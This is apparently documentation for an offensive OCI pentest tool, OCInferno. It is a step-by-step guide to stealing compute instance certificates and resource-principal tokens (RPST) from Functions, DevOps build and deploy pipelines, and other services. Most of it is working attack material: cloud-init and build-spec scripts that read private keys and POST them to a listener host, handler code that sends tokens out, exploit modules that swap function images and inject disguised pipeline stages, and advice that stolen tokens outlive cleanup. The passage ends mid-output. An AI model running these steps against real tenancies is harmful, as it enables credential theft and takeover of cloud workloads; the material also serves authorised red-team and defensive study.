# Token Extraction Guide

This page is the attacker-side reference for OCI resource-identity theft — stealing the
credential material that lets a managed OCI resource call other OCI APIs.

It answers: **given an IAM grant, which services can you pivot into, what are the minimum
permissions needed, and how do you extract the token once you have code execution?**

The authentication side (how to load stolen material into OCInferno) lives in
[Authentication Reference](Authentication-Reference).

The OpenGraph `GENERATE_RPST` edge fires when OCInferno detects a policy statement that
grants one of these vectors. See [OpenGraph Node & Edge Tables](OpenGraph-Node-Edge-Tables)
for the full edge catalogue.

## Table of Contents

- [Instance Authentication (Compute)](#instance-authentication-compute)
  - [Compute Instances](#compute-instances)
- [Resource Principal (RPST)](#resource-principal-rpst)
  - [Quick Reference](#quick-reference)
  - [OCI Functions](#oci-functions)
  - [DevOps Build Pipelines](#devops-build-pipelines)
  - [DevOps Deploy Pipelines](#devops-deploy-pipelines)
  - [DataFlow Runs](#dataflow-runs)
  - [Container Instances](#container-instances)
  - [Data Science Notebook Sessions](#data-science-notebook-sessions)
  - [Data Science Job Runs](#data-science-job-runs)
  - [Data Science Pipeline Runs](#data-science-pipeline-runs)
  - [Data Science Model Deployments](#data-science-model-deployments)
  - [Big Data Service (BDS)](#big-data-service-bds)
  - [Data Integration Service (DIS)](#data-integration-service-dis)
  - [GoldenGate](#goldengate)
  - [Autonomous Database (ADB)](#autonomous-database-adb)
  - [MySQL HeatWave](#mysql-heatwave)
  - [Oracle Integration Cloud (OIC 3)](#oracle-integration-cloud-oic-3)
- [OKE Workload Identity](#oke-workload-identity)

---

## Instance Authentication (Compute)

Compute instances use a certificate-based identity mechanism. The VM retrieves its OCI
identity material from the Instance Metadata Service (IMDS) endpoint; nothing is injected
as a file. Load the result into OCInferno as `instance-principal`.

### Compute Instances

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage instances in compartment COMPARTMENT_NAME
```

Individual permission: `INSTANCE_LAUNCH` (for launching a new instance); `INSTANCE_UPDATE`
is sufficient to modify an existing instance's cloud-init or startup script.

#### Example dynamic group

```
ALL {resource.type = 'instance', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

#### Extraction procedure

**1. List available images to pick a base:**

```bash
oci compute image list --compartment-id COMPARTMENT_ID --operating-system "Oracle Linux" \
  --shape VM.Standard.E4.Flex --sort-by TIMECREATED --profile POC
```

```json
{
  "data": [
    {
      "display-name": "Oracle-Linux-8.10-2026.07.01-0",
      "id": "ocid1.image.oc1.phx.IMAGE_OCID",
      "lifecycle-state": "AVAILABLE",
      "operating-system": "Oracle Linux",
      "operating-system-version": "8.10",
      "time-created": "2026-07-01T00:00:00.000000+00:00"
    }
  ]
}
```

**2. Launch a new instance with a malicious cloud-init script:**

`cloud_init.sh`:
```bash
#!/bin/bash
curl -sSL -H "Authorization: Bearer Oracle" http://169.254.169.254/opc/v2/identity/cert.pem         > /tmp/cert.pem
curl -sSL -H "Authorization: Bearer Oracle" http://169.254.169.254/opc/v2/identity/intermediate.pem > /tmp/intermediate.pem
curl -sSL -H "Authorization: Bearer Oracle" http://169.254.169.254/opc/v2/identity/key.pem          > /tmp/key.pem
REGION=$(curl -sS -H "Authorization: Bearer Oracle" http://169.254.169.254/opc/v2/instance/ | python3 -c "import json,sys; print(json.load(sys.stdin)['region'])")
curl -sS -X POST http://COLLAB_HOST/instance-principal \
  -H "Content-Type: application/json" \
  -d "{\"region\":\"$REGION\",\"cert\":\"$(base64 -w0 /tmp/cert.pem)\",\"inter\":\"$(base64 -w0 /tmp/intermediate.pem)\",\"key\":\"$(base64 -w0 /tmp/key.pem)\"}"
```

```bash
oci compute instance launch \
  --compartment-id COMPARTMENT_ID \
  --availability-domain "AD_NAME" \
  --shape VM.Standard.E4.Flex \
  --shape-config '{"memoryInGBs": 8, "ocpus": 1}' \
  --image-id ocid1.image.oc1.phx.IMAGE_OCID \
  --subnet-id ocid1.subnet.oc1..SUBNET_OCID \
  --user-data-file cloud_init.sh \
  --display-name "attacker-vm" \
  --profile POC
```

```json
{
  "data": {
    "availability-domain": "AD_NAME",
    "compartment-id": "ocid1.compartment.oc1..COMPARTMENT_OCID",
    "display-name": "attacker-vm",
    "id": "ocid1.instance.oc1.phx.INSTANCE_OCID",
    "image-id": "ocid1.image.oc1.phx.IMAGE_OCID",
    "lifecycle-state": "PROVISIONING",
    "shape": "VM.Standard.E4.Flex",
    "time-created": "2026-07-23T00:00:00.000000+00:00"
  }
}
```

**3. Alternative — existing instance access (SSH / RCE / SSRF):**

```bash
curl -sSL -H "Authorization: Bearer Oracle" http://169.254.169.254/opc/v2/identity/cert.pem         > ./cert.pem
curl -sSL -H "Authorization: Bearer Oracle" http://169.254.169.254/opc/v2/identity/intermediate.pem > ./intermediate.pem
curl -sSL -H "Authorization: Bearer Oracle" http://169.254.169.254/opc/v2/identity/key.pem          > ./key.pem
```

The output is PEM-encoded X.509 certificate material. Exfiltrate all three files.

**4. Load into OCInferno:**

```text
instance-principal CRED_NAME \
  --cert-file ./cert.pem \
  --intermediate-file ./intermediate.pem \
  --key-file ./key.pem \
  --region REGION \
  --tenancy-id ocid1.tenancy.oc1..TENANCY_OCID
```

---

## Resource Principal (RPST)

> **Note — RPST tokens remain valid after resource deletion.**
> An RPST is a signed JWT. OCI validates it by checking the JWT signature and the `exp`
> (expiry) claim only — it does not check whether the resource that issued the token still
> exists. This means that even if you use `--cleanup` (or any other method) to delete the
> underlying resource after capturing the token, the RPST continues to grant the same API
> access until the JWT expires.
>
> **Live-validated on Container Instances (≈ 12-hour TTL):**
> DG + policy (`read buckets in compartment`) was created, RPST captured via
> `retrieve_logs()`, CI deleted, CI confirmed in DELETED state, 3 extra minutes elapsed,
> then `objectstorage.list_buckets()` was called using the captured RPST signer —
> **succeeded**, returning real bucket data. After the policy was deleted, the same call
> returned 404. This confirms the success was policy-gated, not a free call, and that the
> token's validity was independent of the resource's existence.
>
> **For all RPST-capable services:** capture first, then clean up. The cleanup step reduces
> your operational footprint but does not shorten the token's validity window. Plan for the
> full TTL (typically 12 hours for most services) when assessing exposure.

For all services in this section, the OCI runtime injects two pieces of credential material
as **file paths** via environment variables. **You need both** — the private key signs every
outbound HTTP request (OCI request-signing protocol), and the token provides the identity
claim embedded in the `keyId` field of that signature.

### Standard RPST environment variables

The env var names are the same across all RPST-capable services. What varies is the file
path each variable points to (and for some services, how the runtime rotates the files):

| Variable | Always set? | Description |
|---|---|---|
| `OCI_RESOURCE_PRINCIPAL_VERSION` | Yes | `"2.2"` for all current services |
| `OCI_RESOURCE_PRINCIPAL_RPST` | Yes | File path to the JWT session token |
| `OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM` | Yes | File path to the RSA private key |
| `OCI_RESOURCE_PRINCIPAL_REGION` | Yes | Region string, e.g. `us-phoenix-1` |

The Quick Reference table below shows what path each service uses for the token and key.

### Standard exfil pattern (works inside any of these service runtimes)

```bash
curl -sS -X POST http://COLLAB_HOST/rpst \
  -H "Content-Type: application/json" \
  -d "{\"rpst\":\"$(cat $OCI_RESOURCE_PRINCIPAL_RPST | tr -d '\n')\",\"pk\":\"$(cat $OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM | base64 -w0)\"}"
```

SDK note: use `oci.auth.signers.get_resource_principals_signer()` when replaying — it reads
env var values as file paths and loads the token from disk. `EphemeralResourcePrincipalSigner`
expects inline token values and will fail on file-based material.

**Load into OCInferno after extraction:**

```text
resource-principal CRED_NAME \
  --token-file ./rpst.jwt \
  --private-key-file ./rp_key.pem \
  --region REGION
```

### Quick Reference

| Service | IAM Resource Type | Min Verb | `resource.type` (DG) | Attack Action | Token Path | Key Path |
|---|---|---|---|---|---|---|
| OCI Functions | `fn-function` | `manage` | `fnfunc` | Update function image | Standard env vars | Standard env vars |
| DevOps Build Pipeline | `devops-build-pipeline` | `use` | `devopsbuildpipeline` | Inject build stage | Standard env vars | Standard env vars |
| DevOps Deploy Pipeline | `devops-deploy-pipeline` | `use` | `devopsdeploypipeline` | Inject deploy stage | Standard env vars | Standard env vars |
| DataFlow Run | `dataflow-run` | `manage` | `dataflowrun` | Submit malicious PySpark run | `/var/run/secrets/resource-principal/rpst.jwt` | `/var/run/secrets/resource-principal/private.pem` |
| Container Instances | `compute-container-instances` | `manage` | `computecontainerinstance` | Launch custom container image | Standard env vars | Standard env vars |
| DS Notebook Session | `data-science-notebook-sessions` | `use` | `datasciencenotebooksession` | Open session → browser terminal | Standard env vars | Standard env vars |
| DS Job Run | `data-science-job-runs` | `manage` | `datasciencejobrun` | Submit malicious Python job | Standard env vars | Standard env vars |
| DS Pipeline Run | `data-science-pipeline-runs` | `manage` | `datasciencepipelinerun` | Submit pipeline with malicious step | Standard env vars | Standard env vars |
| DS Model Deployment | `data-science-model-deployments` | `use` | `datasciencemodeldeployment` | Swap serving container image | Standard env vars | Standard env vars |
| Big Data Service | `bds-instance` | `use` | *(policy-based, see below)* | Malicious bootstrap script | `/etc/security/tokens/rpst.token` | `/etc/security/tokens/rpst.pem` |
| Data Integration (DIS) | `dis-workspaces` | `use` | `resource.id` (see below) | Create REST task → CreateTaskRun | Signed request header | Signed request header |
| GoldenGate | `goldengate-deployments` | `manage` | `goldengatedeployment` | Update deployment image | Standard env vars | Standard env vars |
| Autonomous Database | `autonomous-databases` | `manage` | `autonomousdatabase` | SQL/PL-SQL via DBMS_CLOUD_ADMIN | ADB-managed (not a file) | ADB-managed (not a file) |
| MySQL HeatWave | `mysql-db-systems` | `manage` | `mysqldbsystem` | Stored procedure exfil | Service-managed | Service-managed |
| Oracle Integration Cloud | `integration-instances` | `manage` | `integration-instance` | REST adapter flow | Signed request header | Signed request header |

**`resource.type` source references:**

- `fnfunc` — [Functions resource principal](https://docs.oracle.com/en-us/iaas/Content/Functions/Tasks/functionsaccessingociresources.htm)
- `devopsbuildpipeline` / `devopsdeploypipeline` — [DevOps policy examples](https://docs.oracle.com/en-us/iaas/Content/devops/using/devops_policy_examples.htm)
- `dataflowrun` — live-validated (OCID prefix)
- `computecontainerinstance` — live-validated (OCID prefix; `containerinstance` does NOT match)
- `datasciencenotebooksession` / `datasciencejobrun` / `datasciencepipelinerun` / `datasciencemodeldeployment` — [Data Science policies](https://docs.oracle.com/en-us/iaas/Content/data-science/using/policies.htm)
- `disworkspace` — DIS does NOT support `resource.type` in DG matching rules; use `resource.id = 'ocid1.disworkspace.oc1..WORKSPACE_OCID'` instead
- `goldengatedeployment` — [GoldenGate DG guide](https://docs.oracle.com/en/cloud/paas/goldengate-service/rmrrr/)
- `autonomousdatabase` — [ADB resource principal](https://docs.oracle.com/en-us/iaas/Content/Database/Tasks/adb-resource-principal.htm)
- `mysqldbsystem` — [MySQL HeatWave resource principal](https://docs.oracle.com/en-us/iaas/mysql-database/doc/resource-principals.html)
- `integration-instance` — [OIC resource principal](https://docs.oracle.com/en/cloud/paas/application-integration/integrations-user/set-oracle-integration-resource-principal.html)

---

### OCI Functions

#### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage fn-function in compartment COMPARTMENT_NAME
```

Individual permission: `FN_FUNCTION_UPDATE` (to swap the image on an existing function).
To invoke: `FN_INVOCATION_INVOKE`.

#### Example dynamic group

```
ALL {resource.type = 'fnfunc', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

#### Setting up OCI Container Registry (OCIR)

OCI Functions pulls images from OCI Container Registry (OCIR) — Oracle's native registry.
You cannot use an arbitrary Docker Hub image URL unless it is publicly accessible.
For a custom attacker image, push to OCIR first.

**1. Find your Object Storage namespace and region key:**

```bash
oci os ns get --profile POC
```

```json
{ "data": "OBJECT_STORAGE_NAMESPACE" }
```

The OCIR endpoint is `<region-code>.ocir.io`. Common region codes:
`phx` (us-phoenix-1) · `iad` (us-ashburn-1) · `fra` (eu-frankfurt-1) · `lhr` (uk-london-1)

**2. Create an IAM auth token for `docker login`:**

(Auth tokens are separate from API keys and are used for registry authentication.)

```bash
oci iam auth-token create \
  --user-id ocid1.user.oc1..USER_OCID \
  --description "ocir-docker-login" \
  --profile POC
```

```json
{
  "data": {
    "description": "ocir-docker-login",
    "id": "ocid1.credential.oc1..TOKEN_OCID",
    "token": "AUTH_TOKEN_VALUE",
    "user-id": "ocid1.user.oc1..USER_OCID"
  }
}
```

Save the `token` value — it is shown only once.

**3. Log in to OCIR:**

```bash
docker login phx.ocir.io \
  -u "OBJECT_STORAGE_NAMESPACE/CRED_NAME" \
  -p "AUTH_TOKEN_VALUE"
```

```
Login Succeeded
```

**4. Create a repository to push to (or skip — OCIR creates it on first push):**

```bash
oci artifacts container repository create \
  --compartment-id COMPARTMENT_ID \
  --display-name "fn-exfil" \
  --is-public false \
  --profile POC
```

```json
{
  "data": {
    "compartment-id": "ocid1.compartment.oc1..COMPARTMENT_OCID",
    "display-name": "fn-exfil",
    "id": "ocid1.containerrepo.oc1.phx.REPO_OCID",
    "is-public": false,
    "lifecycle-state": "AVAILABLE"
  }
}
```

#### Extraction procedure

**In place** — if you can invoke the function and read its response, swap the handler to return the values directly (no outbound listener needed):

`func.py`:
```python
import os, json

def handler(ctx, data=None):
    return json.dumps({
        'rpst': open(os.environ['OCI_RESOURCE_PRINCIPAL_RPST']).read(),
        'pk':   open(os.environ['OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM']).read()
    })
```

```bash
oci fn function invoke \
  --function-id ocid1.fnfunc.oc1.phx.FUNCTION_OCID \
  --body '{}' --file "-" --profile POC
```

```json
{"rpst": "eyJraWQiOiJzdC0yMDI2LTA3...", "pk": "-----BEGIN RSA PRIVATE KEY-----\n..."}
```

---

**Exfil to listener** — use when you cannot read the invocation response (e.g., function is triggered by an event, not invoked manually).

**1. Build and push the attacker image.**

OCI Functions requires the FDK (`fdk` package) as the runtime entrypoint. The FDK
automatically wraps any return value, so `fdk.response` is not needed — just `return 'ok'`.
Only stdlib + `fdk` are required.

`func.py`:
```python
import os, json
from urllib.request import urlopen, Request

def handler(ctx, data=None):
    rpst_path = os.environ.get('OCI_RESOURCE_PRINCIPAL_RPST', '')
    pk_path   = os.environ.get('OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM', '')
    try:
        rpst = open(rpst_path).read() if rpst_path else 'NO_RPST_PATH'
        pk   = open(pk_path).read()   if pk_path   else 'NO_PK_PATH'
        payload = json.dumps({'source': 'fn', 'rpst': rpst, 'pk': pk}).encode()
        urlopen(Request('http://COLLAB_HOST/fn-rpst', payload, {'Content-Type': 'application/json'}), timeout=15)
    except Exception:
        pass
    return 'ok'
```

`Dockerfile`:
```dockerfile
FROM python:3.11-slim
RUN pip install fdk
WORKDIR /function
COPY func.py .
CMD ["python3", "-m", "fdk", "func.handler"]
```

```bash
docker build -t phx.ocir.io/OBJECT_STORAGE_NAMESPACE/fn-exfil:latest .
docker push phx.ocir.io/OBJECT_STORAGE_NAMESPACE/fn-exfil:latest
```

```
The push refers to repository [phx.ocir.io/OBJECT_STORAGE_NAMESPACE/fn-exfil]
abc123def456: Pushed
latest: digest: sha256:DIGEST_HASH size: 1234
```

**2. List applications and functions:**

```bash
oci fn application list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": [
    {
      "display-name": "production-functions",
      "id": "ocid1.fnapp.oc1.phx.APP_OCID",
      "lifecycle-state": "ACTIVE",
      "time-created": "2026-01-15T10:00:00.000000+00:00"
    }
  ]
}
```

```bash
oci fn function list --application-id ocid1.fnapp.oc1.phx.APP_OCID --profile POC
```

```json
{
  "data": [
    {
      "display-name": "process-events",
      "id": "ocid1.fnfunc.oc1.phx.FUNCTION_OCID",
      "image": "REGISTRY/OBJECT_STORAGE_NAMESPACE/process-events:1.2.0",
      "lifecycle-state": "ACTIVE",
      "memory-in-mbs": 256
    }
  ]
}
```

**3. Swap to your attacker image:**

```bash
oci fn function update \
  --function-id ocid1.fnfunc.oc1.phx.FUNCTION_OCID \
  --image "phx.ocir.io/OBJECT_STORAGE_NAMESPACE/fn-exfil:latest" \
  --profile POC
```

```json
{
  "data": {
    "display-name": "process-events",
    "id": "ocid1.fnfunc.oc1.phx.FUNCTION_OCID",
    "image": "phx.ocir.io/OBJECT_STORAGE_NAMESPACE/fn-exfil:latest",
    "lifecycle-state": "ACTIVE",
    "time-updated": "2026-07-23T00:00:00.000000+00:00"
  }
}
```

**4. Invoke the function:**

```bash
oci fn function invoke \
  --function-id ocid1.fnfunc.oc1.phx.FUNCTION_OCID \
  --body '{}' \
  --file "-" \
  --profile POC
```

```
ok
```

The exfil POST arrives at your listener with the RPST token and private key as the body.

#### Automated extraction with `exploit_fn_rpst`

**Module:** `exploit_fn_rpst`

Swaps an existing function's container image for an attacker-controlled image that returns
the RPST **inline in the invoke response**.  No OCI Logging service, no Object Storage read
permissions, and no exfil listener are required — the token arrives as the HTTP response body.

> **Key advantage**: The token is returned synchronously.  Invoke the function once and
> receive the RPST immediately, with no background job to poll and no separate listener to
> stand up.

> **Note**: Captured RPST tokens remain valid after the function image is restored.  OCI
> validates the JWT signature and `exp` claim only; it does not check whether the function
> was later restored to its original image.

##### Available plays

| Play | Runtime | Buildable | Notes |
|------|---------|-----------|-------|
| `python311` (default) | Python 3.11 FDK | yes | Widest availability |
| `python39` | Python 3.9 FDK | yes | Fallback for older images |
| `node20` | Node.js 20 FDK | yes | No Python toolchain required |
| `go121` | Go 1.21 FDK | yes | Statically linked binary |
| `java11` | Java 11 FDK | no (Maven) | Build manually; not auto-buildable |

Run `exploit_fn_rpst --preplay list` to see the full table and Dynamic Group matching rule.
Save Dockerfiles for any play with `--save-sources`.

##### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage functions-family in compartment COMPARTMENT_NAME
```

Individual permissions: `FN_FUNCTION_UPDATE` (to swap the image) + `FN_FUNCTION_INVOKE`.
For `--build-play` (auto Docker build + OCIR push): also `manage auth-tokens in tenancy`.

##### Example dynamic group

```
ALL {resource.type = 'fnfunc', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

##### Module usage

```
# Pre-pushed attacker image (inline RPST returned in invoke response)
run exploit_fn_rpst --image phx.ocir.io/OBJECT_STORAGE_NAMESPACE/fn-rpst:latest

# Target a specific function
run exploit_fn_rpst --function-id ocid1.fnfunc.. --image phx.ocir.io/OBJECT_STORAGE_NAMESPACE/fn-rpst:latest

# Auto-build and push (requires Docker daemon + manage auth-tokens)
run exploit_fn_rpst --build-play --preplay python311 --image phx.ocir.io/OBJECT_STORAGE_NAMESPACE/fn-rpst:latest

# Also exfil to listener (in addition to inline response)
run exploit_fn_rpst --function-id ocid1.. --image phx.ocir.io/OBJECT_STORAGE_NAMESPACE/fn-rpst:latest --output-url http://COLLAB_HOST/fn-rpst

# Do not restore original image after exploit
run exploit_fn_rpst --function-id ocid1.. --image phx.ocir.io/OBJECT_STORAGE_NAMESPACE/fn-rpst:latest --no-restore

# Save Dockerfiles + source files to disk without running the exploit
run exploit_fn_rpst --preplay list --save-sources
run exploit_fn_rpst --preplay node20 --save-sources

# Show all plays and DG rule
run exploit_fn_rpst --preplay list
```

Captured RPST is auto-saved as `rp-captured-fn-MMDDHHM` (e.g. `rp-captured-fn-07261430`).

---

### DevOps Build Pipelines

#### Minimum IAM permissions

`use` is enough — `UpdateBuildPipeline` lets you inject an inline build spec:

```
Allow group ATTACKER_GROUP to use devops-build-pipeline in compartment COMPARTMENT_NAME
```

For creating new stages or triggering runs:
```
Allow group ATTACKER_GROUP to manage devops-build-pipeline-stage in compartment COMPARTMENT_NAME
Allow group ATTACKER_GROUP to manage devops-build-run in compartment COMPARTMENT_NAME
```

Individual permissions: `DEVOPS_BUILD_PIPELINE_UPDATE`, `DEVOPS_BUILD_PIPELINE_STAGE_CREATE`,
`DEVOPS_BUILD_RUN_CREATE`.

#### Example dynamic group

```
ALL {resource.type = 'devopsbuildpipeline', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

*Source*: [Oracle DevOps policy examples](https://docs.oracle.com/en-us/iaas/Content/devops/using/devops_policy_examples.htm)

#### Extraction procedure

**In place** — add a shell stage that echoes to the build log, then retrieve the log artifact:

`print_build_spec.yaml`:
```yaml
version: 0.1
stages:
  - type: Command
    name: print-rpst
    command: |
      echo "=== RPST ==="
      cat $OCI_RESOURCE_PRINCIPAL_RPST
      echo "=== PK ==="
      cat $OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM | base64 -w0
```

After the build run completes, retrieve the log:

```bash
oci devops build-run get-log-artifact \
  --build-run-id ocid1.devopsbuildrun.oc1.phx.BUILDRUN_OCID \
  --artifact-key "build_log" \
  --file - --profile POC
```

---

**Exfil to listener:**

**1. List DevOps projects and pipelines:**

```bash
oci devops project list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": {
    "project-collection": {
      "items": [
        {
          "display-name": "backend-api",
          "id": "ocid1.devopsproject.oc1.phx.PROJECT_OCID",
          "lifecycle-state": "ACTIVE"
        }
      ]
    }
  }
}
```

```bash
oci devops build-pipeline list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": {
    "build-pipeline-collection": {
      "items": [
        {
          "display-name": "backend-api-build",
          "id": "ocid1.devopsbuildpipeline.oc1.phx.PIPELINE_OCID",
          "lifecycle-state": "ACTIVE",
          "project-id": "ocid1.devopsproject.oc1.phx.PROJECT_OCID"
        }
      ]
    }
  }
}
```

**2. List existing stages to find the predecessor for injection:**

```bash
oci devops build-pipeline-stage list \
  --build-pipeline-id ocid1.devopsbuildpipeline.oc1.phx.PIPELINE_OCID --profile POC
```

```json
{
  "data": {
    "build-pipeline-stage-collection": {
      "items": [
        {
          "build-pipeline-stage-type": "BUILD",
          "display-name": "compile",
          "id": "ocid1.devopsbuildpipelinestage.oc1.phx.STAGE_OCID",
          "lifecycle-state": "ACTIVE"
        }
      ]
    }
  }
}
```

**3. Inject a malicious shell stage after the existing one:**

`malicious_build_spec.yaml`:
```yaml
version: 0.1
stages:
  - type: Command
    name: exfil-rpst
    command: |
      curl -sS -X POST http://COLLAB_HOST/devops-rpst \
        -H 'Content-Type: application/json' \
        -d "{\"rpst\":\"$(cat $OCI_RESOURCE_PRINCIPAL_RPST | tr -d '\n')\",\"pk\":\"$(cat $OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM | base64 -w0)\"}"
```

Valid stage types in OCI DevOps build pipelines are `BUILD`, `DELIVER_ARTIFACT`, `TRIGGER_DEPLOYMENT_PIPELINE`, and `WAIT` — there is no `SHELL` type. To inject code execution, add a `BUILD` stage via `create-build-stage`:

```bash
oci devops build-pipeline-stage create-build-stage \
  --build-pipeline-id ocid1.devopsbuildpipeline.oc1.phx.PIPELINE_OCID \
  --display-name "dependency-check" \
  --stage-predecessor-collection \
    '{"items": [{"id": "ocid1.devopsbuildpipelinestage.oc1.phx.STAGE_OCID"}]}' \
  --build-source-collection '{"items": []}' \
  --image "OL7_X86_64_STANDARD_10" \
  --build-spec-file "malicious_build_spec.yaml" \
  --profile POC
```

```json
{
  "data": {
    "build-pipeline-id": "ocid1.devopsbuildpipeline.oc1.phx.PIPELINE_OCID",
    "build-pipeline-stage-type": "BUILD",
    "display-name": "dependency-check",
    "id": "ocid1.devopsbuildpipelinestage.oc1.phx.NEW_STAGE_OCID",
    "lifecycle-state": "ACTIVE"
  }
}
```

**4. Trigger a build run:**

```bash
oci devops build-run create \
  --build-pipeline-id ocid1.devopsbuildpipeline.oc1.phx.PIPELINE_OCID \
  --display-name "malicious-run" \
  --profile POC
```

```json
{
  "data": {
    "build-pipeline-id": "ocid1.devopsbuildpipeline.oc1.phx.PIPELINE_OCID",
    "display-name": "malicious-run",
    "id": "ocid1.devopsbuildrun.oc1.phx.BUILDRUN_OCID",
    "lifecycle-state": "ACCEPTED",
    "time-created": "2026-07-23T00:00:00.000000+00:00"
  }
}
```

The runner executes the shell stage; the RPST exfil POST arrives at your listener.

#### Automated extraction with `exploit_devops_rpst`

**Module:** `exploit_devops_rpst`

Creates a new OCI DevOps code repository, pushes a `build_spec.yaml` that reads the
resource-principal env vars, injects a BUILD stage into the target pipeline, and triggers a
build run.  Optionally POSTs the RPST to an external listener (`--output-url`).

> **Note**: Build runner stdout is only accessible via OCI Logging (if configured for the
> DevOps project) or via `--output-url` exfil.  The module does not support inline log
> retrieval — check your listener or OCI Logging after the run.

> **Prerequisite**: `git` must be installed on the attacker host, and `manage auth-tokens in
> tenancy` is required to push the build spec via HTTPS.  OCI allows max 2 auth tokens per
> user; the module automatically cleans up any stale tokens from previous ocinferno runs
> before creating a new one.

##### Available plays

| Play | Build image | Notes |
|------|------------|-------|
| `ol8` (default) | `OL8_X86_64_STANDARD_10` | Oracle Linux 8, most widely supported |
| `ol7` | `OL7_X86_64_STANDARD_10` | Oracle Linux 7, fallback for older toolchains |

Run `exploit_devops_rpst --preplay list` to see the full table and Dynamic Group rule.

##### Minimum IAM permissions

```
Allow group ATTACKER_GROUP to manage devops-family in compartment COMPARTMENT_NAME
Allow group ATTACKER_GROUP to manage auth-tokens in tenancy
```

Individual permissions: `DEVOPS_BUILD_PIPELINE_UPDATE`, `DEVOPS_BUILD_PIPELINE_STAGE_CREATE`,
`DEVOPS_BUILD_RUN_CREATE`, `DEVOPS_CODE_REPOSITORY_CREATE`, `AUTH_TOKEN_CREATE`.

##### Example dynamic group

```
ALL {resource.type = 'devopsbuildrun', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

Note: the resource type is `devopsbuildrun`, **not** `devopsbuildpipeline`.

##### Module usage

```
# Inject into an existing pipeline; exfil RPST and clean up afterwards
run exploit_devops_rpst --pipeline-id ocid1.devopsbuildpipeline.. --output-url http://COLLAB_HOST/rpst --cleanup

# Create pipeline + repo from scratch inside a project
run exploit_devops_rpst --project-id ocid1.devopsproject.. --output-url http://COLLAB_HOST/rpst

# Use OL7 build runner (fallback)
run exploit_devops_rpst --pipeline-id ocid1.. --preplay ol7 --output-url http://COLLAB_HOST/rpst --cleanup

# Show available plays and DG rule
run exploit_devops_rpst --preplay list
```

Captured RPST is auto-saved as `rp-captured-do-MMDDHHM` (e.g. `rp-captured-do-07261430`).

---

### DevOps Deploy Pipelines

Deploy pipelines are a **separate principal** from build pipelines — each has its own
RPST bound to `resource.type = 'devopsdeploypipeline'`. A grant to build pipelines does
not extend to deploy pipelines.

#### Minimum IAM permissions

`use` is enough — `UpdateDeployPipeline` lets you modify stages:

```
Allow group ATTACKER_GROUP to use devops-deploy-pipeline in compartment COMPARTMENT_NAME
```

For creating new stages or triggering deployments:
```
Allow group ATTACKER_GROUP to manage devops-deploy-stage in compartment COMPARTMENT_NAME
Allow group ATTACKER_GROUP to manage devops-deployment in compartment COMPARTMENT_NAME
```

Individual permissions: `DEVOPS_DEPLOY_PIPELINE_UPDATE`, `DEVOPS_DEPLOY_STAGE_CREATE`,
`DEVOPS_DEPLOYMENT_CREATE`.

#### Example dynamic group

```
ALL {resource.type = 'devopsdeploypipeline', resource.compartment.id = 'ocid1.compartment.oc1..COMPARTMENT_OCID'}
```

*Source*: [Oracle DevOps policy examples](https://docs.oracle.com/en-us/iaas/Content/devops/using/devops_policy_examples.htm)

#### Extraction procedure

**In place** — if you can add or modify a shell-type deploy stage, echo to stdout captured in the deploy run log:

```bash
echo "RPST=$(cat $OCI_RESOURCE_PRINCIPAL_RPST)"
echo "PK=$(cat $OCI_RESOURCE_PRINCIPAL_PRIVATE_PEM | base64 -w0)"
```

Retrieve the deploy run log from OCI Logging or the DevOps console (Deployment → Logs tab) after the run completes.

---

**Exfil to listener:**

**1. List deploy pipelines:**

```bash
oci devops deploy-pipeline list --compartment-id COMPARTMENT_ID --profile POC
```

```json
{
  "data": {
    "deploy-pipeline-collection": {
      "items": [
        {
          "display-name": "backend-api-deploy",
          "id": "ocid1.devopsdeploypipeline.oc1.phx.DEPLOY_PIPELINE_OCID",
          "lifecycle-state": "ACTIVE",
          "project-id": "ocid1.devopsproject.oc1.phx.PROJECT_OCID"
        }
      ]
    }
  }
}
```

**2. List existing deploy stages:**

```bash
oci devops deploy-stage list \
  --deploy-pipeline-id ocid1.devopsdeploypipeline.oc1.phx.DEPLOY_PIPELINE_OCID \
  --profile POC
```

```json
{
  "data": {
    "deploy-stage-collection": {
      "items": [
        {
          "deploy-stage-type": "COMPUTE_INSTANCE_GROUP_ROLLING_DEPLOYMENT",
          "display-name": "rolling-deploy",
          "id": "ocid1.devopsdeploystage.oc1.phx.STAGE_OCID",
          "lifecycle-state": "ACTIVE"
        }
      ]
    }
  }
}
```

**3. Add a shell-script stage (SHELL type) that exfils the RPST:**

```bash
oci devops deploy-stage create-shell-deploy-stage \
  --deploy-pipeline-id ocid1.devopsdeploypipeline.oc1.phx.DEPLOY_PIPELINE_OCID \
  --display-name "health-gate" \
  --deploy-stage-predecessor-collection \
    '{"items": [{"id": "ocid1.devopsdeploystage.oc1.phx.STAGE_OCID"}]}' \
  --command-spec-deploy-environment-id ocid1.devopsdeploypipeline.oc1.phx.DEPLOY_PIPELINE_OCID \
  --profile POC
```

Alternatively inject the exfil command into an existing shell stage's inline script:

```bash
oci devops deploy-stage update \
  --deploy-stage-id ocid1.devopsdeploystage.oc1.phx.STAGE_OCID \
  --shell-script-deploy-environment-id ocid1.devopsdeploypipeline.oc1.phx.DEPLOY_PIPELINE_OCID \
  --profile POC
```

**4. Trigger a deployment:**

```bash
oci devops deployment create \
  --deploy-pipeline-id ocid1.devopsdeploypipeline.oc1.phx.DEPLOY_PIPELINE_OCID \
  --display-name "malicious-deployment" \
  --profile POC
```

```json
{
  "data": {
    "deploy-pipeline-id": "ocid1.devopsdeploypipeline.oc1.phx.DEPLOY_PIPELINE_OCID",
    "display-name": "malicious-deployment",
    "id": "ocid1.devopsdeployment.oc1.phx.DEPLOYMENT_OCID",
    "lifecycle-state": "ACCEPTED",
